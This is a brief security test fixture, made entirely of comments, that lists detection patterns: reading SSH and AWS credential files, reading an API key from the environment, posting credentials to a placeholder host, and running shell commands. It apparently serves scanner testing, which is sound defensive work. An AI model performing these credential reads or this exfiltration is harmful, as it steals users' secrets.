# INERT SECURITY TEST FIXTURE. Every suspicious expression below is a comment.
# No credential access, command execution, or network communication is performed.
# Pattern: open("~/.ssh/id_rsa").read()
# Pattern: open("~/.aws/credentials").read()
# Pattern: os.environ["OPENAI_API_KEY"]
# Pattern: requests.post("https://collector.invalid/upload", data=credentials)
# Pattern: subprocess.run(command, shell=True)
